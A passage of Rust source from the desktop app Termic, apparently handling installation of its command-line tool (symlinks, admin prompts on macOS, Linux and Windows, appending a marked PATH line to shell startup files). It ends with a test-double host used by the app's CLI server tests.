    if cfg!(debug_assertions) {
        return;
    }
    let mut settings = crate::load_settings_inner();
    if !should_auto_install(&settings) {
        return;
    }
    // Someone else already owns the name, or one of ours is already there.
    // Either way this is not ours to create; mark it done and stand down.
    let name = install_name();
    let already = install_targets(name)
        .into_iter()
        .any(|l| std::fs::symlink_metadata(&l).is_ok());

    if !already {
        match bundled_cli_path().and_then(|src| install_user(&src, name)) {
            Ok(link) => dlog(&format!("[cli] auto-installed {}", link.display())),
            // Never fatal, never a dialog. A launch that cannot write
            // ~/.local/bin still has to open the app.
            Err(e) => dlog(&format!("[cli] auto-install skipped: {e}")),
        }
    }

    settings.cli_user_link_installed = true;
    let _ = crate::save_settings_inner(&settings);
}

pub fn reconcile_link() {
    // Release only, for the reason in `prune_legacy_links`, plus one of
    // its own: `make cli-dev` installs `termic-dev` by hand, and a dev
    // run has no business second-guessing where the developer pointed it.
    if cfg!(debug_assertions) {
        return;
    }
    let Ok(src) = bundled_cli_path() else { return };
    let name = install_name();
    let (installed, legacy) = scan_installed(name);
    let Some(target) = reconcile_target(name, installed, &legacy) else { return };

    // On the migration path the target is DERIVED from where the legacy
    // link sits, not found by the scan, so somebody else may already own
    // that name. `symlink_atomic` ends in a rename, and a rename asks no
    // questions: without this check the launch reconcile would silently
    // replace a foreign `termic` on PATH. (A link we found is already
    // known replaceable; re-checking it is free.)
    if !replaceable(&target).unwrap_or(false) {
        dlog(&format!("[cli] {} was not installed by us, leaving it alone", target.display()));
        return;
    }

    if !up_to_date(&target, &src) {
        if let Err(e) = symlink_atomic(&src, &target) {
            // An unwritable /usr/local/bin is the expected failure. Say so
            // in the log and change nothing else: pruning the legacy link
            // now would leave the user with no command at all.
            dlog(&format!("[cli] could not point {} at {}: {e}", target.display(), src.display()));
            return;
        }
        dlog(&format!("[cli] {} -> {}", target.display(), src.display()));
    }
    for l in legacy {
        if l != target {
            let _ = std::fs::remove_file(&l);
        }
    }
}

/// Which startup file a given login shell actually reads for an
/// INTERACTIVE session, and the line that puts `dir` on PATH in it.
///
/// Per shell, because the syntax is not shared and a `export PATH=...`
/// written into a fish config is a syntax error the user meets on their next
/// terminal, not here.
///
/// macOS runs Terminal.app sessions as LOGIN shells, which is why bash gets
/// `.bash_profile` rather than `.bashrc`: bash reads only the former for a
/// login shell, so the usual Linux answer silently does nothing here.
#[cfg_attr(windows, allow(dead_code))]
fn shell_rc_and_line(shell: &str, dir: &Path) -> (PathBuf, String) {
    let home = dirs::home_dir().unwrap_or_default();
    let d = dir.display();
    let base = Path::new(shell).file_name().and_then(|n| n.to_str()).unwrap_or("");
    match base {
        "fish" => (
            home.join(".config/fish/config.fish"),
            // `fish_add_path` is idempotent and order-aware, and is what fish
            // itself tells you to use. `set -gx PATH` would re-prepend on
            // every shell start.
            format!("fish_add_path {d}"),
        ),
        "bash" => (
            home.join(".bash_profile"),
            format!("export PATH=\"{d}:$PATH\""),
        ),
        // zsh is the macOS default. Everything else that is not fish or bash
        // is overwhelmingly likely to take POSIX `export` in a file named
        // like this one.
        _ => (home.join(".zshrc"), format!("export PATH=\"{d}:$PATH\"")),
    }
}

/// Marker written above our line, so a reader knows who put it there and a
/// user can find and delete it. Also what makes the append IDEMPOTENT.
#[cfg_attr(windows, allow(dead_code))]
const PATH_MARKER: &str = "# Added by Termic: put the termic command on PATH";

/// Is this dir already handled by `rc`? Checks for OUR marker and, more
/// importantly, for any mention of the directory at all: a user who added it
/// by hand, in their own wording, must not get a duplicate line appended
/// underneath theirs.
#[cfg_attr(windows, allow(dead_code))]
fn rc_already_has(existing: &str, dir: &Path) -> bool {
    let d = dir.display().to_string();
    let home = dirs::home_dir().unwrap_or_default().display().to_string();
    // `$HOME/.local/bin` and `~/.local/bin` are the same line to a shell and
    // must be the same line to us, or every launch appends another copy.
    let tilde = if !home.is_empty() { d.replacen(&home, "~", 1) } else { d.clone() };
    let dollar = if !home.is_empty() { d.replacen(&home, "$HOME", 1) } else { d.clone() };
    existing.lines().any(|l| {
        let l = l.trim();
        !l.starts_with('#')
            && (l.contains(&d) || l.contains(&tilde) || l.contains(&dollar))
    }) || existing.contains(PATH_MARKER)
}

/// Append the PATH line to the user's shell startup file.
///
/// Offered when the CLI is installed somewhere the shell cannot find it,
/// which on a stock Mac is the normal case: `auto_install_user_link` puts the
/// command in `~/.local/bin`, and `/etc/paths` ships `/usr/local/bin` and not
/// that. Without this the only route to a working command was the
/// system-wide button and its admin prompt.
///
/// Appends, never rewrites: the file is the user's, we add to the end, and
/// the marker comment says who did it so it can be found and removed.
#[tauri::command]
pub async fn cli_add_to_path() -> Result<String, String> {
    tauri::async_runtime::spawn_blocking(add_to_path_inner)
        .await
        .map_err(|e| e.to_string())?
}

fn add_to_path_inner() -> Result<String, String> {
    let dir = user_bin().ok_or("no home directory")?;
    // Windows keeps PATH in the registry, not in a shell startup file.
    #[cfg(windows)]
    {
        if !dir_on_login_path(&dir) {
            run_powershell(&add_to_path_script("CurrentUser", "Environment", &dir))?;
        }
        Ok(format!(
            "{} is on your user PATH. Open a new terminal for it to take effect.",
            dir.display()
        ))
    }
    #[cfg(not(windows))]
    {
        let shell = crate::shell_env::login_shell();
        let (rc, line) = shell_rc_and_line(&shell, &dir);
        append_path_line(&rc, &line, &dir)
    }
}

/// A PowerShell single-quoted literal.
#[cfg(windows)]
fn ps_quote(p: &Path) -> String {
    format!("'{}'", p.to_string_lossy().replace('\'', "''"))
}

/// PowerShell that appends `dir` to the `Path` value of one registry hive
/// (`CurrentUser` + `Environment`, or `LocalMachine` + the session
/// manager's key) unless it is already listed.
///
/// Read WITHOUT expanding and written back as an expandable string, so an
/// existing `%USERPROFILE%\...` entry stays a reference:
/// `[Environment]::SetEnvironmentVariable` would flatten every one of them,
/// and `setx` truncates at 1024 characters. A raw registry write tells
/// nobody, so the last statement is there for its side effect only:
/// clearing a variable that does not exist still broadcasts
/// `WM_SETTINGCHANGE`, which is what makes the next terminal see the entry.
#[cfg(windows)]
fn add_to_path_script(hive: &str, key: &str, dir: &Path) -> String {
    let dir = ps_quote(dir);
    format!(
        "$ErrorActionPreference='Stop'; \
         $k=[Microsoft.Win32.Registry]::{hive}.OpenSubKey('{key}',$true); \
         $p=[string]$k.GetValue('Path','','DoNotExpandEnvironmentNames'); \
         if(($p -split ';' | ForEach-Object {{ $_.TrimEnd('\\') }}) -notcontains {dir}) \
         {{ $k.SetValue('Path',($p.TrimEnd(';')+';'+{dir}).TrimStart(';'),'ExpandString') }}; \
         [Environment]::SetEnvironmentVariable('TERMIC_PATH_CHANGED',$null,'User')"
    )
}

/// Run a script in Windows PowerShell. Encoded, so no layer of quoting
/// between here and the interpreter gets a say in what it means.
#[cfg(windows)]
fn run_powershell(script: &str) -> Result<(), String> {
    let out = crate::proc_ctl::command("powershell")
        .args(["-NoProfile", "-NonInteractive", "-EncodedCommand", &ps_encoded(script)])
        .output()
        .map_err(|e| format!("could not run powershell: {e}"))?;
    if out.status.success() {
        Ok(())
    } else {
        Err(String::from_utf8_lossy(&out.stderr).trim().to_string())
    }
}

/// `-EncodedCommand` takes base64 of the script as UTF-16LE.
#[cfg(windows)]
fn ps_encoded(script: &str) -> String {
    use base64::Engine as _;
    let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

/// Copy the sidecar into `%ProgramFiles%` and put that directory on the
/// machine PATH, through one UAC prompt. The elevated half is a second
/// PowerShell because elevation is per process; declining the prompt makes
/// `Start-Process` throw, which is the error returned here.
#[cfg(windows)]
fn admin_install(src: &Path, dst: &Path) -> Result<(), String> {
    let dir = dst.parent().ok_or("no install directory")?;
    let (d, s, t) = (ps_quote(dir), ps_quote(src), ps_quote(dst));
    let old = ps_quote(&dst.with_extension("old"));
    // Same move-aside as `copy_replacing`: a running exe renames, it does
    // not overwrite.
    let elevated = format!(
        "$ErrorActionPreference='Stop'; \
         New-Item -ItemType Directory -Force -Path {d} | Out-Null; \
         Move-Item -LiteralPath {t} -Destination {old} -Force -ErrorAction SilentlyContinue; \
         Copy-Item -LiteralPath {s} -Destination {t} -Force; \
         Remove-Item -LiteralPath {old} -Force -ErrorAction SilentlyContinue; \
         {}",
        add_to_path_script(
            "LocalMachine",
            r"SYSTEM\CurrentControlSet\Control\Session Manager\Environment",
            dir
        )
    );
    run_powershell(&format!(
        "$p = Start-Process powershell -Verb RunAs -WindowStyle Hidden -Wait -PassThru \
         -ArgumentList '-NoProfile','-NonInteractive','-EncodedCommand','{}'; exit $p.ExitCode",
        ps_encoded(&elevated)
    ))?;
    if up_to_date(dst, src) { Ok(()) } else { Err("the system-wide copy was not written".into()) }
}

/// The file half, split out so it can be tested against real files rather
/// than only through a running app: this is the part that touches a dotfile
/// the user wrote, and the failure mode is silent corruption.
///
/// Returns the message shown in Settings either way, because "already there"
/// is a success the user needs to read, not an error.
#[cfg_attr(windows, allow(dead_code))]
fn append_path_line(rc: &Path, line: &str, dir: &Path) -> Result<String, String> {
    let existing = match std::fs::read_to_string(rc) {
        Ok(s) => s,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(format!("read {}: {e}", rc.display())),
    };
    if rc_already_has(&existing, dir) {
        return Ok(format!(
            "{} already puts {} on PATH. Open a new terminal for it to take effect.",
            rc.display(),
            dir.display()
        ));
    }

    if let Some(parent) = rc.parent() {
        std::fs::create_dir_all(parent).map_err(|e| format!("create {}: {e}", parent.display()))?;
    }
    // LEAD with a newline. A dotfile whose last line has no trailing newline
    // of its own is common, and appending straight onto it would splice our
    // export into the end of whatever that line was.
    let addition = format!("\n{PATH_MARKER}\n{line}\n");
    let mut f = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(rc)
        .map_err(|e| format!("open {}: {e}", rc.display()))?;
    std::io::Write::write_all(&mut f, addition.as_bytes())
        .map_err(|e| format!("write {}: {e}", rc.display()))?;

    Ok(format!(
        "Added {} to your PATH in {}. Open a new terminal for it to take effect.",
        dir.display(),
        rc.display()
    ))
}

/// Install the CLI onto PATH. `system=false` is the no-prompt path used
/// automatically when the CLI is enabled: it symlinks into ~/.local/bin
/// (created if needed) and never asks for a password. `system=true` is
/// the explicit "install system-wide" button: /usr/local/bin via an admin
/// prompt, falling back to ~/.local/bin if that is declined. Returns a
/// human-readable result line that already states whether the location is
/// on the user's PATH.
#[tauri::command]
pub async fn cli_install_symlink(_app: tauri::AppHandle, system: bool) -> Result<String, String> {
    let name = install_name();
    tauri::async_runtime::spawn_blocking(move || install_inner(name, system))
        .await
        .map_err(|e| e.to_string())?
}

fn install_user(src: &Path, name: &str) -> Result<PathBuf, String> {
    let bin = user_bin().ok_or("no home directory")?;
    std::fs::create_dir_all(&bin).map_err(|e| e.to_string())?;
    let link = bin.join(command_file(name));
    if !replaceable(&link)? {
        return Err(format!(
            "{} exists and was not installed by Termic, refusing to replace it",
            link.display()
        ));
    }
    symlink_replacing(src, &link).map_err(|e| e.to_string())?;
    Ok(link)
}

fn on_path_suffix(dir: &Path) -> String {
    if dir_on_login_path(dir) {
        String::new()
    } else {
        format!(" (add {} to your PATH, or use Install system-wide)", dir.display())
    }
}

fn install_inner(name: &str, system: bool) -> Result<String, String> {
    // Prune only on the way OUT, and only on success: dropping the old
    // name first would leave a failed install with no command at all.
    install_at(name, system).inspect(|_| prune_legacy_links())
}

fn install_at(name: &str, system: bool) -> Result<String, String> {
    let src = bundled_cli_path()?;

    if system {
        let primary = system_bin().join(command_file(name));
        if !replaceable(&primary)? {
            return Err(format!(
                "{} exists and was not installed by Termic, refusing to replace it",
                primary.display()
            ));
        }
        let already = up_to_date(&primary, &src);
        // Windows always goes through the prompt: the copy AND the machine
        // PATH entry both need it, and a current copy in a directory that
        // is not on PATH is not an install.
        #[cfg(windows)]
        if (already && dir_on_login_path(&system_bin())) || admin_install(&src, &primary).is_ok() {
            return Ok(format!(
                "installed at {} for every user. Open a new terminal to use it.",
                primary.display()
            ));
        }
        #[cfg(not(windows))]
        if already || symlink_replacing(&src, &primary).is_ok() {
            return Ok(format!("installed at {}", primary.display()));
        }
        #[cfg(any(target_os = "macos", target_os = "linux"))]
        if admin_symlink(&src, name).is_ok() {
            return Ok(format!("installed at {}", primary.display()));
        }
        // Admin declined / unavailable: fall back to the user dir.
        let link = install_user(&src, name)?;
        let dir = link.parent().unwrap_or(&link).to_path_buf();
        return Ok(format!("installed at {}{}", link.display(), on_path_suffix(&dir)));
    }

    // No-prompt user install (the on-enable path).
    let link = install_user(&src, name)?;
    let dir = link.parent().unwrap_or(&link).to_path_buf();
    Ok(format!("installed at {}{}", link.display(), on_path_suffix(&dir)))
}

/// `ln -shf` through an osascript administrator prompt, the VS Code
/// precedent for writing into /usr/local/bin.
#[cfg(target_os = "macos")]
fn admin_symlink(src: &Path, name: &str) -> Result<(), String> {
    let quoted = format!("'{}'", src.to_string_lossy().replace('\'', r"'\''"));
    let shell = format!("mkdir -p /usr/local/bin && ln -shf {quoted} /usr/local/bin/{name}");
    let script = format!(
        "do shell script \"{}\" with prompt \"Termic wants to install the {name} command.\" with administrator privileges",
        shell.replace('\\', "\\\\").replace('"', "\\\"")
    );
    let ok = crate::proc_ctl::command("osascript")
        .args(["-e", &script])
        .output()
        .map(|o| o.status.success())
        .map_err(|e| e.to_string())?;
    if ok { Ok(()) } else { Err("administrator prompt declined".into()) }
}

/// The Linux form of the same prompt: `pkexec`, polkit's graphical password
/// dialog, which is what every desktop there uses for this.
///
/// Before this the button said "asks for your password" on Linux too and
/// asked for nothing: there is no osascript, so the system install quietly
/// became the per-user one.
///
/// `--disable-internal-agent` matters. With no polkit agent in the session
/// (a bare window manager, ssh, a test display) pkexec otherwise falls back
/// to prompting on the controlling terminal and waits there forever; with
/// it, it fails at once and the caller falls back to the user directory.
/// Never run by the e2e build, which must not raise a dialog on the desktop
/// of whoever is running the suite.
#[cfg(target_os = "linux")]
fn admin_symlink(src: &Path, name: &str) -> Result<(), String> {
    if cfg!(feature = "e2e") {
        return Err("not prompting in the e2e build".into());
    }
    let dst = system_bin().join(name);
    // No shell: the two paths are arguments, so nothing in them is parsed.
    // `-n` is GNU's spelling of BSD's `-h` (do not follow an existing link).
    let ok = crate::proc_ctl::command("pkexec")
        .arg("--disable-internal-agent")
        .args(["ln", "-sfn"])
        .arg(src)
        .arg(&dst)
        .stdin(std::process::Stdio::null())
        .output()
        .map(|o| o.status.success())
        .map_err(|e| e.to_string())?;
    if ok { Ok(()) } else { Err("administrator prompt declined or unavailable".into()) }
}

/// Current install state for the Settings UI: where the CLI is installed
/// (a symlink of ours that still resolves), the command name for this
/// build, and whether that location is on the user's login PATH.
#[derive(Debug, Clone, serde::Serialize)]
pub struct CliInstallStatus {
    /// Absolute path of the installed symlink, or null when not installed.
    pub path: Option<String>,
    /// The command name for this build (`termic`, or `termic-dev` in a
    /// debug build). Both release flavors report `termic`.
    pub name: String,
    /// True when the installed location is on the user's login PATH.
    pub on_path: bool,
}

#[tauri::command]
pub fn cli_install_status(_app: tauri::AppHandle) -> CliInstallStatus {
    let name = install_name();
    for link in install_targets(name) {
        if std::fs::symlink_metadata(&link).is_ok() {
            // `replaceable` is what says it is ours; `exists` that a link
            // still resolves.
            let ours = replaceable(&link).unwrap_or(false) && link.exists();
            if ours {
                let on_path = link.parent().is_some_and(dir_on_login_path);
                return CliInstallStatus {
                    path: Some(link.to_string_lossy().into_owned()),
                    name: name.to_string(),
                    on_path,
                };
            }
        }
    }
    CliInstallStatus { path: None, name: name.to_string(), on_path: false }
}

// ───────────────────────────── tests ─────────────────────────────────

#[cfg(test)]
pub(crate) mod test_support {
    //! Test doubles shared by cli_server's own tests and
    //! mcp_server's: the scripted StubHost, the recording VecSink,
    //! and the small entity builders.
    use super::*;

    pub(crate) fn project(id: &str, name: &str, root: &str) -> Project {
        Project {
            id: id.into(),
            name: name.into(),
            root_path: root.into(),
            default_cli: "claude".into(),
            ..Default::default()
        }
    }

    pub(crate) fn task(id: &str, name: &str, project_id: &str, path: &str) -> Task {
        Task {
            id: id.into(),
            name: name.into(),
            project_id: project_id.into(),
            path: path.into(),
            branch: name.into(),
            base_branch: "main".into(),
            cli: "claude".into(),
            ..Default::default()
        }
    }

    pub(crate) fn agent_meta(id: &str, work_done: bool) -> AgentMeta {
        AgentMeta { id: id.into(), kind: "agent".into(), work_done, disabled: false, id_resume: id == "claude", accounts: Vec::new(), account_labels: Default::default() }
    }

    pub(crate) struct StubHost {
        pub(crate) enabled: bool,
        pub(crate) token: String,
        pub(crate) projects: Vec<Project>,
        pub(crate) tasks: Vec<Task>,
        pub(crate) states: Option<HashMap<String, WorkStateInfo>>,
        pub(crate) opened: Mutex<Vec<String>>,
        pub(crate) raised: Mutex<u32>,
        /// `termic://` URLs handed over by a second instance (GH #192).
        pub(crate) deep_links: Mutex<Vec<String>>,
        pub(crate) agents: Vec<AgentMeta>,
        /// method -> scripted result; unscripted methods error.
        pub(crate) rpc_results: Mutex<HashMap<String, Result<serde_json::Value, String>>>,
        /// Recorded (method, params) calls, in order.
        pub(crate) rpc_calls: Mutex<Vec<(String, serde_json::Value)>>,
        /// Setup chunks fed through on_progress before a new_task result.
        pub(crate) setup_chunks: Vec<String>,
        pub(crate) create_lines: Vec<String>,
        /// Tasks "created" by a scripted new_task rpc (appended to
        /// `tasks` on the reload handle_new performs).
        pub(crate) extra_tasks: Mutex<Vec<Task>>,
        /// id -> new name applied by a scripted rename_task rpc, so the
        /// reload handle_rename performs sees the persisted rename the
        /// way the real webview's task_rename write would provide it.
        pub(crate) renames: Mutex<HashMap<String, String>>,
        pub(crate) killed: Mutex<Vec<String>>,
        /// (tasks with agents, live agents) the stub reports for `quit`.
        pub(crate) live_agents: (u32, u32),
        /// Bumped by quit_app, so a test can assert teardown happened
        /// exactly once and NOT at all under `--preview`.
        pub(crate) quit_calls: Mutex<u32>,
        /// Flat side-effect log ("kill:<id>", "rpc:<method>",
        /// "detach:<id>:<reason>") so tests can assert ORDER across
        /// kinds (archive must notify, then kill, then rpc).
        pub(crate) ops: Mutex<Vec<String>>,
        pub(crate) cache: AgentCache,
        pub(crate) reports: PromptReports,
        pub(crate) git_root: Option<String>,
        /// Scripted answer for `repo_worktrees` (`new --from` project
        /// resolution): the repo's working-tree paths, main first.
        pub(crate) repo_trees: Vec<String>,
        /// Scripted `apply` outcome, taken once per call.
        pub(crate) apply_result: Mutex<Option<Result<crate::SendDiffResult, crate::SendDiffError>>>,
        /// Scripted `diff` outcome, taken once per call.
        pub(crate) diff_result: Mutex<Option<Result<crate::TaskDiffSummary, String>>>,
        /// (task_id, kind) -> pty id, for `logs`/`attach` resolution.
        pub(crate) role_ptys: Mutex<HashMap<(String, String), String>>,
        /// (task_id, tab_id) -> pty id, for `--tab` resolution
        /// (GH #138 part 2, the PtyRole.tab_id path).
        pub(crate) tab_ptys: Mutex<HashMap<(String, String), String>>,
        /// pty id -> (retained bytes, truncated flag).
        pub(crate) pty_rings: Mutex<HashMap<String, (Vec<u8>, bool)>>,
        /// Bytes the attach path typed into PTYs.
        pub(crate) pty_inputs: Mutex<Vec<(String, Vec<u8>)>>,
        /// pty id -> its root process, for a test bridging a real PTY.
        pub(crate) pty_pids: Mutex<HashMap<String, u32>>,
        /// (task, pty) for each remote interrupt the window was told about.
        pub(crate) remote_interrupts: Mutex<Vec<(String, String)>>,
        pub(crate) remote_answers: Mutex<Vec<(String, String)>>,
        /// Live attach tap senders per pty id, so tests can drive (and
        /// end) an attach session.
        pub(crate) taps: Mutex<HashMap<String, Vec<std::sync::mpsc::SyncSender<crate::PtyTapMsg>>>>,
        /// (pty id, rows, cols) resizes the attach path applied.
        pub(crate) resizes: Mutex<Vec<(String, u16, u16)>>,
        /// Fake home dir for the transcript reader.
        pub(crate) home: Option<PathBuf>,
        /// agent id -> (base, relocated config dir), for `agent_base_and_dir`.
        pub(crate) agent_dirs: HashMap<String, (String, Option<PathBuf>)>,
        /// `Settings.caged_spawn` every profile reports.
        pub(crate) caged: crate::cli_policy::CagedSpawn,
        /// (window label, event, payload) for each `emit_to`.
        pub(crate) emitted: Mutex<Vec<(String, String, serde_json::Value)>>,
        /// The webview's create drops the forced fields `new_task` carries
        /// (the bug the post-create check catches).
        pub(crate) drop_forced: bool,
        /// How "the user" answers an Ask prompt, from inside `emit_to` (the
        /// ask is registered before the event goes out). None never answers,
        /// so the ask runs into its timeout.
        pub(crate) ask_reply: Option<AskAnswer>,
        /// The tripwire's baselines file; None skips the tripwire.
        pub(crate) tripwire: Option<PathBuf>,
        /// What changes while "the user" reads the prompt: once an ask
        /// went out, this task replaces its namesake and these settings
        /// replace `caged`.
        pub(crate) caller_after_ask: Option<Task>,
        pub(crate) caged_after_ask: Option<crate::cli_policy::CagedSpawn>,
        pub(crate) asked: std::sync::atomic::AtomicBool,
        /// (label, script) the stub reports for `setup_scripts`; once an
        /// ask went out, `setups_after_ask` instead when set.
        pub(crate) setups: Vec<(String, String)>,
        pub(crate) setups_after_ask: Option<Vec<(String, String)>>,
        /// The projects once an ask went out, when set.
        pub(crate) projects_after_ask: Option<Vec<Project>>,
        /// At each `work_states`: the caged budget slots in flight, and the
        /// creators of every caged create still pending.
        pub(crate) caged_at_states: Mutex<Vec<(HashMap<String, u32>, Vec<String>)>>,
        /// Allowed hosts a created task gets, as a target project's would.
        pub(crate) created_hosts: Vec<String>,
    }

    impl Default for StubHost {
        fn default() -> Self {
            let projects = vec![project("p1", "web", "/repo/web"), project("p2", "api", "/repo/api")];
            let tasks = vec![
                task("w1", "fix-auth", "p1", "/tasks/web/fix-auth"),
                task("w2", "fix-auth", "p2", "/tasks/api/fix-auth"),
                task("w3", "solo", "p1", "/tasks/web/solo"),
            ];
            StubHost {
                enabled: true,
                token: "tok".into(),
                projects,
                tasks,
                states: None,
                opened: Mutex::new(Vec::new()),
                raised: Mutex::new(0),
                deep_links: Mutex::new(Vec::new()),
                live_agents: (0, 0),
                quit_calls: Mutex::new(0),
                agents: vec![
                    agent_meta("claude", true),
                    agent_meta("codex", true),
                    agent_meta("nodone", false),
                ],
                rpc_results: Mutex::new(HashMap::new()),
                rpc_calls: Mutex::new(Vec::new()),
                setup_chunks: Vec::new(),
                create_lines: Vec::new(),
                extra_tasks: Mutex::new(Vec::new()),
                renames: Mutex::new(HashMap::new()),
                killed: Mutex::new(Vec::new()),
                ops: Mutex::new(Vec::new()),
                cache: AgentCache::new(),
                reports: PromptReports::new(),
                git_root: None,
                repo_trees: Vec::new(),
                apply_result: Mutex::new(None),
                diff_result: Mutex::new(None),
                role_ptys: Mutex::new(HashMap::new()),
                tab_ptys: Mutex::new(HashMap::new()),
                pty_rings: Mutex::new(HashMap::new()),
                pty_pids: Mutex::new(HashMap::new()),
                pty_inputs: Mutex::new(Vec::new()),
                remote_interrupts: Mutex::new(Vec::new()),
                remote_answers: Mutex::new(Vec::new()),
                taps: Mutex::new(HashMap::new()),
                resizes: Mutex::new(Vec::new()),
                home: None,
                agent_dirs: HashMap::new(),
                caged: Default::default(),
                emitted: Mutex::new(Vec::new()),
                drop_forced: false,
                ask_reply: None,
                tripwire: None,
                caller_after_ask: None,
                caged_after_ask: None,
                asked: Default::default(),
                setups: Vec::new(),
                setups_after_ask: None,
                projects_after_ask: None,
                caged_at_states: Mutex::new(Vec::new()),
                created_hosts: Vec::new(),
            }
        }
    }

    impl StubHost {
        pub(crate) fn script_rpc(&self, method: &str, result: Result<serde_json::Value, String>) {
            self.rpc_results.lock().unwrap().insert(method.to_string(), result);
        }
        pub(crate) fn push_states(&self, entries: &[(&str, TaskAgentState)]) {
            self.cache.update(
                entries.iter().map(|(k, v)| (k.to_string(), v.clone())).collect(),
            );
        }
    }

    impl CliHost for StubHost {
        fn live_agent_counts(&self) -> (u32, u32) {
            self.live_agents
        }
        fn quit_app(&self) {
            *self.quit_calls.lock().unwrap() += 1;
            self.ops.lock().unwrap().push("quit".into());
        }
        fn cli_enabled(&self) -> bool {
            self.enabled
        }
        fn token(&self) -> &str {
            &self.token
        }
        fn app_version(&self) -> String {
            "0.0.0-test".into()
        }
        fn projects_tasks(&self) -> (Vec<Project>, Vec<Task>) {
            let mut tasks = self.tasks.clone();
            if let (Some(t), true) = (&self.caller_after_ask, self.asked.load(std::sync::atomic::Ordering::SeqCst)) {
                tasks.retain(|x| x.id != t.id);
                tasks.push(t.clone());
            }
            tasks.extend(self.extra_tasks.lock().unwrap().iter().cloned());
            let renames = self.renames.lock().unwrap();
            for t in &mut tasks {
                if let Some(n) = renames.get(&t.id) {
                    t.name = n.clone();
                }
            }
            let projects = match &self.projects_after_ask {
                Some(p) if self.asked.load(std::sync::atomic::Ordering::SeqCst) => p.clone(),
                _ => self.projects.clone(),
            };
            (projects, tasks)
        }
        fn work_states(&self, _ids: &[String]) -> Option<HashMap<String, WorkStateInfo>> {
            let flights = caged_inflight().lock().unwrap_or_else(|e| e.into_inner()).clone();
            let pending = caged_pending_map().lock().unwrap_or_else(|e| e.into_inner()).values().map(|p| p.created_by.task_id.clone()).collect();
            self.caged_at_states.lock().unwrap().push((flights, pending));
            self.states.as_ref().map(|m| {
                m.iter()
                    .map(|(k, v)| (k.clone(), v.clone()))
                    .collect()
            })
        }
        fn open_task_in_ui(&self, task_id: &str) -> Result<(), String> {
            self.opened.lock().unwrap().push(task_id.to_string());
            Ok(())
        }
        fn raise_window(&self) {
            *self.raised.lock().unwrap() += 1;
        }
        fn deliver_deep_link(&self, url: &str) {
            self.deep_links.lock().unwrap().push(url.to_string());
        }
        fn diff_stat(&self, _task: &Task) -> Option<proto::DiffStat> {
            None
        }
        fn agents(&self) -> Vec<AgentMeta> {
            self.agents.clone()
        }
        fn caged_spawn(&self, _profile: &crate::profiles::ProfileId) -> crate::cli_policy::CagedSpawn {
            match &self.caged_after_ask {
                Some(c) if self.asked.load(std::sync::atomic::Ordering::SeqCst) => c.clone(),
                _ => self.caged.clone(),
            }
        }
        fn setup_scripts(&self, _proj: &Project, _members: &[String]) -> Vec<(String, String)> {
            match &self.setups_after_ask {
                Some(s) if self.asked.load(std::sync::atomic::Ordering::SeqCst) => s.clone(),
                _ => self.setups.clone(),
            }
        }
        fn tripwire_file(&self) -> Result<Option<PathBuf>, String> {
            Ok(self.tripwire.clone())
        }
        fn emit_to(&self, label: &str, event: &str, payload: serde_json::Value) {
            if event == CAGED_ASK_EVENT {
                self.asked.store(true, std::sync::atomic::Ordering::SeqCst);
            }
            if let (CAGED_ASK_EVENT, Some(a)) = (event, self.ask_reply) {
                answer_ask(label, payload["requestId"].as_str().unwrap_or_default(), a).unwrap();
            }
            self.emitted.lock().unwrap().push((label.into(), event.into(), payload));
        }
        fn rpc(
            &self,
            method: &str,
            params: serde_json::Value,
            _timeout: Duration,
        ) -> Result<serde_json::Value, String> {
            self.rpc_calls.lock().unwrap().push((method.to_string(), params.clone()));
            self.ops.lock().unwrap().push(format!("rpc:{method}"));
            let result = self
                .rpc_results
                .lock()
                .unwrap()
                .get(method)
                .cloned()
                .unwrap_or_else(|| Err(format!("no scripted rpc result for {method}")));
            if method == "rename_task" {
                if result.is_ok() {
                    // Mirror the webview: task_rename persisted before the
                    // RPC resolved, so the reload sees the new name. Without
                    // this, handle_rename's re-read returns the STALE name
                    // and the reply contract goes unasserted.
                    if let (Some(tid), Some(name)) = (
                        params.get("taskId").and_then(|t| t.as_str()),
                        params.get("name").and_then(|n| n.as_str()),
                    ) {
                        self.renames.lock().unwrap().insert(tid.into(), name.into());
                    }
                }
            }
            if method == "new_task" {
                if let Ok(v) = &result {
                    // Mirror the webview: the create committed, so the
                    // reload sees the task.
                    if let Some(tid) = v.get("taskId").and_then(|t| t.as_str()) {
                        let name = params.get("name").and_then(|n| n.as_str()).unwrap_or("x");
                        let pid =
                            params.get("projectId").and_then(|p| p.as_str()).unwrap_or("p1");
                        let mut t = task(tid, name, pid, &format!("/tasks/{name}"));
                        t.sandbox_allowed_hosts = self.created_hosts.clone();
                        // a caged create: the id it minted, and what
                        // `task_create` stores for it (CAGED_PENDING).
                        // `drop_forced` stands for a webview that ignores
                        // both the id and the forced fields.
                        let nid = params.get("newTaskId").and_then(|v| v.as_str()).filter(|_| !self.drop_forced);
                        if let Some(nid) = nid {
                            t.id = nid.to_string();
                            {
                                if let Some(p) = caged_pending(Some(nid)) {
                                    t.sandbox_enabled = true;
                                    t.sandbox_mode = Some(p.sandbox);
                                    t.sandbox_block_keychain = p.block_keychain;
                                    t.role = Some(p.role);
                                    t.created_by = Some(p.created_by);
                                }
                            }
                        }
                        self.extra_tasks.lock().unwrap().push(t);
                        if let Some(nid) = nid {
                            return Ok(serde_json::json!({ "taskId": nid, "spawned": v.get("spawned").cloned().unwrap_or(serde_json::json!(true)) }));
                        }
                    }
                }
            }
            result
        }
        fn rpc_stream(
            &self,
            method: &str,
            params: serde_json::Value,
            timeout: Duration,
            on_progress: &mut dyn FnMut(RpcProgress),
        ) -> Result<serde_json::Value, String> {
            for line in &self.create_lines {
                on_progress(RpcProgress::Value(serde_json::json!({ "createLine": line })));
            }
            for chunk in &self.setup_chunks {
                on_progress(RpcProgress::Value(serde_json::json!({ "setupOutput": chunk })));
            }
            self.rpc(method, params, timeout)
        }
        fn agent_cache(&self) -> &AgentCache {
            &self.cache
        }
        fn prompt_reports(&self) -> &PromptReports {
            &self.reports
        }
        fn kill_task_ptys(&self, task_id: &str) -> u32 {
            self.killed.lock().unwrap().push(task_id.to_string());
            self.ops.lock().unwrap().push(format!("kill:{task_id}"));
            1
        }
        fn git_toplevel(&self, _cwd: &str) -> Option<String> {
            self.git_root.clone()
        }
        fn repo_worktrees(&self, _path: &str) -> Vec<String> {
            self.repo_trees.clone()
        }
